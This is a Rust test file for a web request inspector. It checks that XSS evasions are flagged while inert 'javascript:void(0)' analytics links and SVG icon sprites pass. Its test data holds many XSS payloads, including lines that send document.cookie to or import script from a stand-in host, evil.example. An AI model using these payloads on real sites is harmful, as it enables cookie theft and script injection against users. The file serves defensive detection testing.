//! Cross-site scripting: evasions, inert script URIs and SVG drawings.

use crate::inspect::Inspector;
use crate::inspect::inert::{inert_script_uris, inert_svg_drawing};

#[test]
fn xss_evasions_are_blocked() {
    let w = Inspector::new();
    for v in [
        "＜script＞alert(1)＜/script＞",
        "\u{bc}script\u{be}alert(1)\u{bc}/script\u{be}",
        "ja&tab;vascript:alert(1)",
        "\"onzoom=alert(1)",
        "window[\"alert\"](window[\"document\"][\"cookie\"])",
        "[].sort.call`${alert}1337`",
        "!![]+[]",
        "<x:script xmlns:x=\"http://www.w3.org/1999/xhtml\">alert(1)</x:script>",
        "<p style=\"background:url(javascript:alert(1))\">",
    ] {
        let f = w.inspect_value("query:q", v, false).expect(v);
        assert!(f.score >= 7.0, "{v}: {f:?}");
    }
    assert!(
        w.inspect_value("path", "/javascript-manual/document.cookie", false)
            .is_none_or(|f| f.score < 7.0)
    );
}

/// `javascript:void(0)` runs nothing: analytics record it as the clicked link (an
/// Adobe-style click-map cookie, a tracked link URL). Any script beyond it still blocks.
#[test]
fn inert_script_uris_pass_and_script_after_them_blocks() {
    let w = Inspector::new();
    let score =
        |location: &str, v: &str| w.inspect_value(location, v, true).map_or(0.0, |f| f.score);
    // made-up values of the recorded shapes: the click-map cookie nests its link in
    // encoded parameters, the tracker sends the link as a query value
    let click_map = "shop%3D%2526c.%2526a.%2526activitymap.%2526page%253Dhome%2526link%253DMenu%2526region%253Dnav%2526.activitymap%2526.a%2526.c%2526pid%253Dhome%2526oid%253Djavascript%25253Avoid(0)%25253B%2526oidt%253D2%2526ot%253DA";
    for (location, v) in [
        ("cookie:s_x", click_map),
        ("cookie:s_x", &click_map.replace("%25253B", "")),
        (
            "cookie:s_x",
            &click_map.replace("%25253B", "%25253B%25257D"),
        ),
        ("query:link_url", "javascript:void(0)"),
        ("query:link_url", "javascript:void(0);"),
        ("query:link_url", "javascript: void 0"),
        ("query:link_url", "JavaScript:Void(0)"),
        ("query:dest", "javascript:void(0)&ot=A&pe=lnk_o"),
        ("query:link_url", "javascript:;"),
    ] {
        assert!(score(location, v) < 7.0, "{location}: {v}");
    }
    // the end of an HTML attribute right after `void(0)`
    assert!(inert_script_uris("<a href=\"javascript:void(0)\">"));
    assert!(inert_script_uris("<a href='javascript:void(0)'>"));
    assert!(!inert_script_uris("javascript:void(0);'<b>'"));
    assert!(!inert_script_uris("javascript:void(0) 'x'"));
    assert!(!inert_script_uris("javascript:void(0)&x=>alert(1)"));
    // the quote that opened the URI closes it after `;`; a string literal in `void()`
    assert!(inert_script_uris("{\"d\":\"javascript:void(0);\",\"x\":1}"));
    assert!(inert_script_uris("<a href='javascript:void(0);'>"));
    assert!(inert_script_uris("javascript:void('0');"));
    assert!(!inert_script_uris("\"javascript:void(0);\"+import('//x')"));
    assert!(!inert_script_uris("'javascript:void(0);\""));
    assert!(!inert_script_uris("javascript:void(0);\"x\""));
    assert!(!inert_script_uris("javascript:void('0'+x());"));
    assert!(!inert_script_uris("javascript:void('\\');x()//');"));
    for v in [
        "javascript:void(0);alert(1)",
        "javascript:void(alert(1))",
        "javascript:void(0)&alert(1)",
        "javascript:void(0)||alert(document.domain)",
        "javascript:void(0),alert(1)",
        "javascript:void(0)%0aalert(1)",
        "javascript:void(0)/**/;alert(1)",
        "javascript:void(0)&x==alert(1)",
        "javascript:void(0);(alert(1))",
        "javascript:void(0);[alert(1)]",
        "javascript:void 0;fetch('//evil.example/'+document.cookie)",
        "javascript:alert(1)",
        "pid=home&oid=javascript:void(0)&ot=A&u=javascript:alert(1)",
        "vbscript:msgbox(1)",
    ] {
        assert!(score("query:link_url", v) >= 7.0, "{v}");
        assert!(score("cookie:s_x", v) >= 7.0, "{v}");
    }
}

/// A script URI's script is code wherever its call stands: after a comment and a line
/// break, after a statement, behind operators, parentheses or a keyword; an assignment
/// runs too. A script that is empty, a comment or `void(0)`, and prose that names the
/// language, run nothing.
#[test]
fn script_uris_with_code_anywhere_in_their_script_block() {
    let w = Inspector::new();
    let score =
        |location: &str, v: &str| w.inspect_value(location, v, true).map_or(0.0, |f| f.score);
    for v in [
        "javascript://%0aalert(1)",
        "javascript://x.example/%0d%0aprint()",
        "javascript:1;alert(1)",
        "javascript:0,alert(1)",
        "javascript:!alert(1)",
        "javascript:void alert(1)",
        "javascript:typeof alert(1)",
        "javascript:{alert(1)}",
        "javascript:(alert)(1)",
        "javascript:(()=>alert(1))()",
        "javascript:alert?.(1)",
        "javascript:await import('//evil.example/x.js')",
        "javascript:location=name",
        "javascript:location.href='//evil.example'",
        "javascript:a=alert;a(1)",
    ] {
        assert!(score("query:url", v) >= 7.0, "{v}");
        assert!(score("cookie:s_x", v) >= 7.0, "{v}");
    }
    for v in [
        "javascript://",
        "javascript:// see the docs",
        "javascript:",
        // `a=:` is a syntax error: nothing runs
        "{ \"javascript:a=:,\":\"foo\" }",
        "pid=home&oid=javascript:;&ot=A&oidt=1",
        "pid=home&oid=javascript:void(0)&ot=A&x=f(1)",
        "In JavaScript: x = 5 assigns five",
        "JavaScript: (the language) is fun",
        "Skills: JavaScript: 5 years, Python: 3 years",
        "Learn JavaScript: new features in ES2024",
    ] {
        assert!(score("query:q", v) < 7.0, "{v}");
    }
}

/// Shapes, text, gradients, clips: inert. Anything that runs, loads, links, animates or
/// could hide a CSS function in an escape: not.
#[test]
fn inert_svg_drawing_is_shapes_alone() {
    for v in [
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><path d=\"m0 0h9\"/></svg>",
        "data:image/svg+xml,<svg viewbox=\"0 0 9 9\"><g><rect width=\"9\"/><text>a</text></g></svg>",
        "<svg><defs><clippath id=\"c\"><rect/></clippath></defs><path clip-path=\"url(#c)\" d=\"m0\"/></svg>",
        "{\"icon\":\"<svg xmlns=\\\"http://www.w3.org/2000/svg\\\"><path d=\\\"m0\\\"/><\\/svg>\"}",
        "<?xml version=\"1.0\"?><svg><polygon points=\"0,0 9,0 4,9\"/></svg>",
        // an icon sprite: a copy of an element of the same document
        "<svg><use href=\"#a\"/></svg>",
        "<svg class=\"i\"><use xlink:href='#i-check'></use></svg>",
        "<svg><symbol id=\"a\"><path d=\"m0\"/></symbol></svg>",
    ] {
        assert!(inert_svg_drawing(v), "{v}");
    }
    for v in [
        "<path d=\"m0\"/>",
        "<svg><path/></svg><img src=x>",
        "<svg><image href=\"//x.example/a.png\"/></svg>",
        "<svg><use href=\"//x.example/s.svg#a\"/></svg>",
        "<svg><use xlink:href=\"data:image/svg+xml,<svg id='a'>…</svg>#a\"/></svg>",
        "<svg><use href=#a href=/s.svg#a /></svg>",
        "<svg><path xlink:href=\"//x.example/\"/></svg>",
        "<svg/onload=x()>",
        "<svg><path d=\"m0\" data-x=\"1\" onclick=\"x()\"/></svg>",
        "<svg><path d=\"m0\" style=\"fill:url(http://x.example/#a)\"/></svg>",
        "<svg><rect style=\"background:image-set('//x.example/a' 1x)\"/></svg>",
        "<svg><rect fill=\"\\75 rl(//x.example/a#b)\"/></svg>",
        "<svg><!-- <script>x()</script> --></svg>",
        "<svg><desc><![cdata[</desc><b>x</b>]]></desc></svg>",
        "<svg><text>javascript:x()</text></svg>",
        "<svg><animate attributename=\"fill\" to=\"red\"/></svg>",
    ] {
        assert!(!inert_svg_drawing(v), "{v}");
    }
}

/// An inline SVG sprite (`<use xlink:href="#icon">`) refers to an element of the same
/// document: no XSS and no SQL comment, in a form post, JSON or a query. The same
/// attributes with a script URI, a `data:` document or another host still block.
#[test]
fn svg_sprite_references_pass_and_references_elsewhere_block() {
    let w = Inspector::new();
    let score = |location: &str, v: &str| {
        w.inspect_value(location, v, location.starts_with("query"))
            .map_or(0.0, |f| f.score)
    };
    for location in ["body:comment", "json.html", "query:q"] {
        for v in [
            "<svg><use xlink:href=\"#icon\"/></svg>",
            "<svg class=\"i\" aria-hidden=\"true\"><use xlink:href=\"#i-check\"></use></svg> Save",
            "<svg><use href='#cart'></use></svg>",
        ] {
            assert!(score(location, v) < 7.0, "{location}: {v}");
        }
        for v in [
            "<svg><a xlink:href=\"javascript:alert(1)\"><text y=\"9\">x</text></a></svg>",
            "<svg><use xlink:href=\"data:image/svg+xml;base64,PHN2ZyBpZD0ieCI+PC9zdmc+#x\"/></svg>",
            "x\" xlink:href=\"javascript:alert(1)",
            "\"><svg><use xlink:href=\"//evil.example/x.svg#a\"/></svg>",
            "<svg><animate xlink:href=\"#a\" attributename=\"href\" values=\"javascript:alert(1)\"/></svg>",
        ] {
            assert!(score(location, v) >= 7.0, "{location}: {v}");
        }
    }
}
